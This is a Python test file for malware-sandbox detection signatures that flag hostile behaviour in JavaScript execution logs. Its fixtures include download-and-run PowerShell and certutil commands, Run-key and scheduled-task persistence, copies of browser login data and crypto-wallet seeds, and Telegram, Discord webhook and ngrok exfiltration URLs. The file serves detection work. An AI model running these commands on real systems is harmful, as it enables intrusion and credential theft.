import base64

from modules.signatures.windows.js_log import (
    JsCredentialAccess,
    JsDiscovery,
    JsDownloadExecute,
    JsEvalDownloadedCode,
    JsEvalLargeCode,
    JsExfilChannel,
    JsLolbinSpawn,
    JsPersistence,
    JsRawTcp,
    JsSelfDelete,
    JsSpawnsProcess,
)

ALL = (
    JsSpawnsProcess,
    JsDownloadExecute,
    JsEvalLargeCode,
    JsEvalDownloadedCode,
    JsPersistence,
    JsLolbinSpawn,
    JsDiscovery,
    JsCredentialAccess,
    JsExfilChannel,
    JsSelfDelete,
    JsRawTcp,
)


def _results(*events):
    return {"js_log": {"events": list(events)}}


def _spawn(pid, command, *args):
    return {"pid": pid, "event": "process_spawn", "api": "spawn", "command": command, "args": list(args)}


def _encoded(script):
    return base64.b64encode(script.encode("utf-16-le")).decode()


def test_no_js_log():
    for cls in ALL:
        assert cls({}).run() is False


def test_spawns_process():
    sig = JsSpawnsProcess(
        _results({"pid": 4, "event": "process_spawn", "api": "spawn", "command": "cmd", "args": ["/c", "whoami"]})
    )
    assert sig.run() is True
    assert sig.data == [{"pid": 4, "api": "spawn", "command": "cmd /c whoami"}]


def test_download_then_execute_needs_all_three_steps_in_one_process():
    events = [
        {"pid": 1, "event": "http_response", "status": 200},
        {"pid": 1, "event": "file_write", "path": r"C:\Users\a\AppData\Local\Temp\Stage2.EXE"},
        {"pid": 2, "event": "process_spawn", "command": r"C:\Users\a\AppData\Local\Temp\stage2.exe", "args": []},
        {"pid": 1, "event": "process_spawn", "command": "cmd", "args": ["/c", "start", "stage2.exe"]},
    ]
    sig = JsDownloadExecute(_results(*events))
    assert sig.run() is True
    assert sig.data == [{"pid": 1, "file": r"C:\Users\a\AppData\Local\Temp\Stage2.EXE", "command": "cmd /c start stage2.exe"}]

    # Written before anything was received: no match.
    assert JsDownloadExecute(_results(events[1], events[0], events[3])).run() is False


def test_download_execute_matches_whole_names_of_executables():
    received = {"pid": 1, "event": "http_response", "status": 200}
    spawn = {"pid": 1, "event": "process_spawn", "command": r"C:\Temp\abc.exe", "args": []}
    # "c.exe" is the end of "abc.exe", so it is not the file that was written.
    assert JsDownloadExecute(_results(received, {"pid": 1, "event": "file_write", "path": r"C:\Temp\c.exe"}, spawn)).run() is False
    spawn["command"] = r"C:\Temp\c.exe"
    assert JsDownloadExecute(_results(received, {"pid": 1, "event": "file_write", "path": r"C:\Temp\c.exe"}, spawn)).run() is True
    # A data file the script later names is not a download run.
    cache = {"pid": 1, "event": "file_write", "path": r"C:\Temp\cache.json"}
    node = {"pid": 1, "event": "process_spawn", "command": "node", "args": ["cache.json"]}
    assert JsDownloadExecute(_results(received, cache, node)).run() is False


def test_eval_large_code_and_hostile_fields():
    big = {"pid": 3, "event": "eval", "body": {"text": "x" * 4096, "truncated": True}}
    small = {"pid": 3, "event": "eval", "body": {"text": "1+1", "truncated": False}}
    sig = JsEvalLargeCode(_results(small, big))
    assert sig.run() is True
    assert sig.data == [{"pid": 3, "code": "x" * 256}]

    hostile = _results(
        {"pid": {"a": 1}, "event": "file_write", "path": None}, {"event": "process_spawn", "args": "notalist"}, "junk"
    )
    for cls in ALL:
        cls(hostile).run()


def test_signatures_see_last_events_of_a_cut_log():
    results = {
        "js_log": {
            "events": [{"pid": 1, "event": "http_response", "status": 200}, {"pid": 1, "event": "file_write", "path": "a.exe"}],
            "last_events": [{"pid": 1, "event": "process_spawn", "command": "a.exe", "args": []}],
        }
    }
    assert JsDownloadExecute(results).run() is True
    assert JsSpawnsProcess(results).run() is True


CODE = "var x = 1; console.log('second stage, long enough to be compared by its first characters');"


def test_eval_downloaded_code():
    stage = [
        {"pid": 1, "event": "http_request", "request_id": 1, "url": "http://203.0.113.9/stage"},
        {"pid": 1, "event": "http_response_body", "request_id": 1, "body": {"text": CODE, "truncated": False}},
        {"pid": 1, "event": "eval", "body": {"text": CODE, "truncated": False}},
    ]
    sig = JsEvalDownloadedCode(_results(*stage))
    assert sig.run() is True
    assert sig.data == [{"pid": 1, "url": "http://203.0.113.9/stage", "code": CODE}]

    # The sample fills in a tag after the start of the code, so only the first characters must match.
    filled = dict(stage[2], body={"text": CODE.replace("first", "filled-in"), "truncated": False})
    assert CODE.index("first") >= 64
    assert JsEvalDownloadedCode(_results(stage[0], stage[1], filled)).run() is True
    # Bun logs the response body after the eval that runs it, so the order is not checked.
    assert JsEvalDownloadedCode(_results(stage[2], stage[0], stage[1])).run() is True
    # Another process received the code.
    assert JsEvalDownloadedCode(_results(stage[0], stage[1], dict(stage[2], pid=2))).run() is False
    # Code that starts differently is not the response.
    different = dict(stage[2], body={"text": "console.log('something else entirely, long enough to compare');"})
    assert JsEvalDownloadedCode(_results(stage[0], stage[1], different)).run() is False
    # A package document fetched, then unrelated code evaluated: a common library pattern.
    registry = dict(stage[1], body={"text": '{"name":"left-pad","dist-tags":{"latest":"1.3.0"}}', "truncated": False})
    assert JsEvalDownloadedCode(_results(stage[0], registry, stage[2])).run() is False


def test_persistence():
    startup = r"C:\Users\a\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\update.vbs"
    sig = JsPersistence(_results({"pid": 3, "event": "file_copy", "path": r"C:\Temp\u.vbs", "dest": startup}))
    assert sig.run() is True
    assert sig.data == [{"pid": 3, "file": startup}]

    run_key = r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v update /d x.exe"
    assert JsPersistence(_results(_spawn(3, "cmd", "/c", "reg add " + run_key))).run() is True
    assert JsPersistence(_results(_spawn(3, "schtasks", "/create", "/tn", "u", "/tr", "x.vbs"))).run() is True

    # Reading a key, querying a task, or a file named like the folder but not in it.
    assert JsPersistence(_results(_spawn(3, "reg", "query", run_key.split(" /v")[0]))).run() is False
    assert JsPersistence(_results(_spawn(3, "schtasks", "/query"))).run() is False
    assert JsPersistence(_results({"pid": 3, "event": "file_write", "path": r"C:\Temp\startup.log"})).run() is False


def test_lolbin_spawn_severity_follows_the_pattern():
    positives = [
        (("mshta", "https://example.com/a.hta"), 2),
        (("certutil", "-urlcache", "-f", "http://example.com/a.exe", "a.exe"), 2),
        (("wscript", r"C:\Users\a\AppData\Local\Temp\a.vbs"), 2),
        (("powershell", "-NoProfile", "-EncodedCommand", _encoded("Write-Output 1")), 2),
        (("powershell", "-c", "iex (New-Object Net.WebClient).DownloadString('http://example.com/a')"), 3),
        (("powershell", "-e", _encoded("IEX (iwr http://example.com/a.ps1)")), 3),
    ]
    for args, severity in positives:
        sig = JsLolbinSpawn(_results(_spawn(4, *args)))
        assert sig.run() is True, args
        assert sig.as_result()["severity"] == severity, args

    negatives = [
        ("certutil", "-hashfile", "a.exe", "SHA256"),
        ("regsvr32", "/s", "x.dll"),
        ("rundll32", "shell32.dll,Control_RunDLL"),
        ("powershell", "-NoProfile", "-Command", "Get-Date"),
        ("powershell", "-File", r"C:\build\run.ps1"),
        ("git", "--version"),
        ("cmd", "/c", "echo hi"),
    ]
    for args in negatives:
        assert JsLolbinSpawn(_results(_spawn(4, *args))).run() is False, args


def test_discovery_needs_three_tools_in_one_process():
    events = [_spawn(5, "cmd", "/c", "whoami"), _spawn(5, "ipconfig", "/all"), _spawn(5, "tasklist")]
    sig = JsDiscovery(_results(*events))
    assert sig.run() is True
    assert sig.data == [{"pid": 5, "tools": ["ipconfig", "tasklist", "whoami"]}]
    # Later spawns in the same process do not report it again.
    more = JsDiscovery(_results(*events, _spawn(5, "cmd", "/c", "echo", "hi"), _spawn(5, "whoami")))
    assert more.run() is True
    assert len(more.data) == 1

    # Two tools, one tool repeated, and three tools split over three processes are not enough.
    assert JsDiscovery(_results(*events[:2])).run() is False
    assert JsDiscovery(_results(_spawn(5, "whoami"), _spawn(5, "whoami"), _spawn(5, "whoami"))).run() is False
    split = [_spawn(5, "whoami"), _spawn(6, "ipconfig"), _spawn(7, "tasklist")]
    assert JsDiscovery(_results(*split)).run() is False
    assert JsDiscovery(_results(_spawn(5, "git", "--version"), _spawn(5, "node", "-v"), _spawn(5, "npm", "ci"))).run() is False


def test_credential_access_copies_of_browser_wallet_and_chat_data():
    chrome = r"C:\Users\a\AppData\Local\Google\Chrome\User Data\Default\Login Data"
    sig = JsCredentialAccess(_results({"pid": 6, "event": "file_copy", "path": chrome, "dest": r"C:\Temp\x"}))
    assert sig.run() is True
    assert sig.severity == 3
    assert sig.data == [{"pid": 6, "file": chrome, "dest": r"C:\Temp\x"}]

    wallet = r"C:\Users\a\AppData\Roaming\Exodus\exodus.wallet\seed.seco"
    assert JsCredentialAccess(_results(_spawn(6, "cmd", "/c", "copy", wallet, r"C:\Temp\x"))).run() is True
    leveldb = r"C:\Users\a\AppData\Roaming\discord\Local Storage\leveldb\000003.log"
    assert JsCredentialAccess(_results({"pid": 6, "event": "file_move", "path": leveldb, "dest": r"C:\Temp\y"})).run() is True

    # Same names outside a browser profile, a browser file that is not a secret, and an ordinary copy.
    assert JsCredentialAccess(_results({"pid": 6, "event": "file_copy", "path": r"C:\Temp\app\cookies.json"})).run() is False
    prefs = chrome.replace("Login Data", "Preferences")
    assert JsCredentialAccess(_results({"pid": 6, "event": "file_copy", "path": prefs})).run() is False
    assert JsCredentialAccess(_results(_spawn(6, "robocopy", r"C:\project", r"D:\backup"))).run() is False


def test_exfil_channels():
    positives = [
        {"pid": 1, "event": "http_request", "request_id": 1, "url": "https://api.telegram.org/bot123:ABC/sendMessage"},
        {"pid": 2, "event": "http_request", "request_id": 2, "url": "https://discord.com/api/webhooks/1/token"},
        {"pid": 2, "event": "dns_query", "request_id": 3, "host": "abc123.ngrok.io"},
        {"pid": 2, "event": "ws_connect", "conn_id": 4, "url": "wss://my-tunnel.trycloudflare.com/"},
    ]
    sig = JsExfilChannel(_results(*positives))
    assert sig.run() is True
    assert [item["channel"] for item in sig.data] == ["api.telegram.org", "discord.com", "ngrok.io", "trycloudflare.com"]
    assert sig.data[0]["target"] == "https://api.telegram.org/bot123:ABC/sendMessage"

    # Other paths on the same hosts, bare DNS lookups of bot APIs, and names that only end the same way.
    negatives = [
        {"pid": 1, "event": "http_request", "request_id": 1, "url": "https://registry.npmjs.org/left-pad"},
        {"pid": 1, "event": "http_request", "request_id": 2, "url": "https://api.github.com/repos/x/y/releases"},
        {"pid": 1, "event": "http_request", "request_id": 3, "url": "https://discord.com/app"},
        {"pid": 1, "event": "http_request", "request_id": 4, "url": "https://pastebin.com/raw/abc"},
        {"pid": 1, "event": "dns_query", "request_id": 5, "host": "api.telegram.org"},
        {"pid": 1, "event": "dns_query", "request_id": 6, "host": "discord.com"},
        {"pid": 1, "event": "dns_query", "request_id": 7, "host": "notngrok.io"},
    ]
    assert JsExfilChannel(_results(*negatives)).run() is False


def test_self_delete():
    script = r"C:\Users\a\AppData\Local\Temp\drop.cjs"
    processes = [{"pid": 7, "argv": ["C:\\Program Files\\nodejs\\node.exe", script]}]

    def results(*events):
        return {"js_log": {"processes": processes, "events": list(events)}}

    sig = JsSelfDelete(results({"pid": 7, "event": "file_delete", "path": script.upper()}))
    assert sig.run() is True
    assert sig.data == [{"pid": 7, "file": script.upper()}]

    assert (
        JsSelfDelete(results({"pid": 7, "event": "file_delete", "path": r"C:\Users\a\AppData\Local\Temp\data.json"})).run() is False
    )
    assert JsSelfDelete(results({"pid": 7, "event": "file_delete", "path": r"C:\Other\drop.cjs"})).run() is False
    assert JsSelfDelete(results({"pid": 8, "event": "file_delete", "path": script})).run() is False
    no_script = {
        "js_log": {
            "processes": [{"pid": 8, "argv": ["node", "-e", "x"]}],
            "events": [{"pid": 8, "event": "file_delete", "path": script}],
        }
    }
    assert JsSelfDelete(no_script).run() is False


def test_raw_tcp_to_public_address_on_an_uncommon_port():
    connect = {"pid": 9, "event": "tcp_connect", "conn_id": 1, "host": "8.8.8.8", "port": "4444"}
    send = {"pid": 9, "event": "tcp_send", "conn_id": 1, "body": {"text": "hello", "truncated": False}}
    sig = JsRawTcp(_results(connect, send))
    assert sig.run() is True
    assert sig.data == [{"pid": 9, "ip": "8.8.8.8", "port": 4444}]

    # Loopback and private addresses, web and mail ports, names rather than addresses, no data sent,
    # and data sent on another connection.
    negatives = [
        _results(dict(connect, host="127.0.0.1"), send),
        _results(dict(connect, host="10.0.0.5"), send),
        _results(dict(connect, port="443"), dict(send)),
        _results(dict(connect, host="evil.example"), send),
        _results(connect),
        _results(connect, dict(send, conn_id=2)),
    ]
    for results in negatives:
        assert JsRawTcp(results).run() is False


def test_new_signatures_survive_hostile_fields():
    events = [
        {"pid": [1], "event": "eval", "body": "text"},
        {"pid": 1, "event": "http_request", "request_id": {}, "url": ["x"]},
        {"pid": 1, "event": "http_response_body", "request_id": [], "body": {"text": None}},
        {"pid": 1, "event": "ws_receive", "conn_id": {}, "body": None},
        {"pid": 1, "event": "tcp_connect", "conn_id": {}, "host": None, "port": {}},
        {"pid": 1, "event": "tcp_send", "conn_id": None},
        {"pid": 1, "event": "file_delete", "path": 5},
        {"pid": 1, "event": "file_copy", "path": None, "dest": None},
        {"pid": 1, "event": "dns_query", "host": None},
        {"pid": 1, "event": "process_spawn", "command": None, "args": None},
        {"pid": 1, "event": "process_spawn", "command": 3, "args": [None, {}]},
    ]
    processes = [{"pid": 1, "argv": None}, {"pid": {}, "argv": ["x", "y.js"]}, "junk"]
    hostile = {"js_log": {"events": events, "processes": processes}}
    for cls in ALL:
        cls(hostile).run()
